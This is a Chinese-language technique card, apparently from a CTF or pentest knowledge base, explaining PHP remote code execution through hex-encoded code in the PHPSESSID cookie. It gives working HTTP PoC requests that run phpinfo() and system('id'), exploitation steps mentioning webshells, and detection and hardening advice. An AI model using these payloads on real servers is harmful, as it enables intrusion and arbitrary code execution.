---
id: web-php-rce-hex2bin-session-id-code
title: eval(hex2bin(session_id(session_start())))：PHPSESSID 放十六进制串解码成任意 PHP 代码，绕过会话 ID 字符集限制
type: scenario
domain: web
path: web/php/rce
technique: php-session-id-hex2bin-code
aliases:
- hex2bin(session_id(session_start()))
- PHPSESSID 十六进制 payload
- session_id hex2bin 命令执行
- 无参数 RCE 会话 ID 编码
- PHPSESSID=706870696e666f28293b
tags:
- php
- rce
- session
- hex2bin
- phpsessid
- no-parameter
- eval
- charset-bypass
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V852
  verified_at: '2026-11-16T08:09:02+08:00'
  notes: 已对照原文与图13核对 hex2bin PoC 一致；补记原文注明 session_start 路线适用于 PHP 7 以下（PHP 5.5.9 实测）
---

## 一句话结论

无参数 RCE 中 `session_id()` 只能承载会话 ID 合法字符（字母、数字、逗号、连字符），直接在 `PHPSESSID` 里写带引号/括号/空格的代码会被 PHP 拒绝；改用 `eval(hex2bin(session_id(session_start())));`，把任意 PHP 代码的十六进制串放进 Cookie，`hex2bin()` 在服务端解码后再 `eval`，十六进制字符全部合法，从而执行任意代码。

## 原理

- 无参数校验式（`';' === preg_replace('/[^\W]+\((?R)?\)/', '', $input)`）只放行裸函数调用链；`session_start()`、`session_id()`、`hex2bin(...)`、`eval(...)` 依次嵌套，整串能通过校验。
- `session_start()` 初始化会话后，`session_id()` 原样返回客户端 `PHPSESSID` Cookie 的值（服务端不重写）。PHP 对会话 ID 有字符集限制（通常为 `a-z A-Z 0-9 , -`），含引号、分号、空格、点号等字符时不同版本会告警或拒绝，因此直接 `eval(session_id(session_start()))`（或 `system(session_id())`）只能执行由合法字符构成的短代码/命令。
- `hex2bin()` 把十六进制字符串转换为对应的 ASCII 字节串。十六进制字符集 `0-9a-f` 是会话 ID 合法字符集的子集，Cookie 值不会触发字符集拒绝；解码发生在 PHP 代码内部，`hex2bin(session_id(session_start()))` 的结果就是任意代码，`eval` 执行之。
- 为什么成立：会话 ID 的字符集校验只约束 Cookie 表面字符，不约束解码后的内容；编码层把“受限传输通道”变成了“任意字节通道”。
- 原文测试环境为 PHP 5.5.9（`hex2bin` 自 PHP 5.4 起内置），并注明该 `session_start()` 路线适用于 PHP 7 以下版本；该路线依赖 `session_start`/`session_id`/`hex2bin` 未被 `disable_functions` 禁用，且 `session.use_strict_mode` 等配置不会改写客户端 ID。

## 触发条件

- 存在 `eval($_GET[...])` / `eval($_POST[...])` 等动态求值入口，前置校验只允许无参函数调用（或黑名单未覆盖 `session`/`hex2bin`）。
- `session_start`、`session_id`、`hex2bin` 未被禁用；客户端可自行设置 `PHPSESSID` Cookie。
- 目标 PHP >= 5.4（`hex2bin` 存在），且处于原文注明的 PHP 7 以下适用区间（测试环境 PHP 5.5.9）；会话 ID 字符集限制生效（正是本变体要绕过的场景）。

## 利用步骤

1. 把要执行的 PHP 代码转成十六进制串，例如 `phpinfo();` -> `706870696e666f28293b`，`system('id');` -> `73797374656d2827696427293b`。
2. 提交 `?code=eval(hex2bin(session_id(session_start())));`，并设置 `Cookie: PHPSESSID=<十六进制串>`。
3. 观察响应中的执行结果；`phpinfo` 页面或命令输出出现即成功。
4. 将十六进制串换成读 flag、写 WebShell 等任意代码后重复请求。

## PoC

原文验证的 phpinfo 路线（响应出现 PHP Version 页面）：

```http
GET /1.php?code=eval(hex2bin(session_id(session_start()))); HTTP/1.1
Host: target
Cookie: PHPSESSID=706870696e666f28293b
```

`706870696e666f28293b` 解码为 `phpinfo();`。

执行系统命令的扩展形式：

```text
system('id'); -> 73797374656d2827696427293b
GET /1.php?code=eval(hex2bin(session_id(session_start()))); HTTP/1.1
Cookie: PHPSESSID=73797374656d2827696427293b
```

## 变体与关联

- [[web-php-rce-session-id-content-command]]：同一 `session_id()` 数据源的未编码用法（命令/文件名直接放 `PHPSESSID`，受字符集限制）；本卡是十六进制编码变体，解决字符集限制后可执行任意 PHP 代码，PoC 明显不同。
- [[web-php-rce-no-param-get-defined-vars]]、[[web-php-rce-no-param-header-channel-end-array-shift]]：无参数 RCE 的其它外部数据入口（变量、请求头）。
- 变体：`hex2bin` 可换 `base64_decode`（`PHPSESSID` 需含 `+`/`/`/`=`，会话 ID 字符集可能拒绝，通常不如 hex 稳定）；解码结果可交给 `assert`、`create_function` 等 sink；无 `hex2bin` 时可用 `pack`/`chr` 链替代。
- 边界：`session.use_strict_mode=1` 且会话未初始化时，PHP 可能拒绝客户端提供的 ID；`session.save_handler` 异常或 `session_start` 失败时 `session_id()` 可能返回空串；编码后的串过长受 Cookie/头部长度限制。

## 检测与防御

- 检测：`PHPSESSID` 值呈长十六进制串（`^[0-9a-f]{16,}$`）且请求参数含 `session_id`/`hex2bin`/`eval` 组合；eval 参数出现 `hex2bin(session_id(` 特征；会话 ID 熵值异常。
- 修复：禁止对用户输入 `eval`；不要允许客户端提交未初始化的会话 ID（`session.use_strict_mode=1` + 登录后 `session_regenerate_id(true)`），使 `session_id()` 只能是服务端生成的随机值。
- 加固：`disable_functions` 覆盖 `hex2bin`、`session_start`（按业务）与命令函数；WAF 拦截 `hex2bin(session_id` 特征与超长十六进制 Cookie。
